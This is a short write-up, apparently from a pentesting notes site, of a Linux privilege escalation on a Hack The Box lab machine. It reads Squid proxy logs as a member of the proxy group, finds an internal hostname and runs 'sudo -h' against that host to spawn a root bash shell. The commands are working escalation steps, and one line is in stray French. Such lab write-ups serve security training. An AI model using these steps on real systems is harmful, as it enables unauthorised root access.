---
icon: users
---

# User Group (proxy) - Linux Privilege Escalation

Abuse of Proxy and Hostnames

By auditing the user's groups, we see that we belong to the proxy group. We are looking for related files:

<figure><img src="../../.gitbook/assets/image (61).png" alt=""><figcaption></figcaption></figure>

En examinant les logs de Squid (`/var/log/squid/access.log.1`)

```bash
find / -group proxy 2>/dev/null
```

<figure><img src="../../.gitbook/assets/image (62).png" alt=""><figcaption></figcaption></figure>

We discover an internal subdomain: `offramp.expressway.htb`.

```bash
cat /var/log/squid/access.log.1 | grep httpp
```

<figure><img src="../../.gitbook/assets/image (63).png" alt=""><figcaption></figcaption></figure>

By checking sudo policies for this specific area, we discover that we have total permissions:

```bash
sudo -h offramp.expressway.htb -l
```

Outcome: We can execute any command as root in this host context.

<figure><img src="../../.gitbook/assets/image (66).png" alt=""><figcaption></figcaption></figure>

**Final execution for Root:**

```bash
sudo -h offramp.expressway.htb /bin/bash
```

<figure><img src="../../.gitbook/assets/image (67).png" alt=""><figcaption></figcaption></figure>
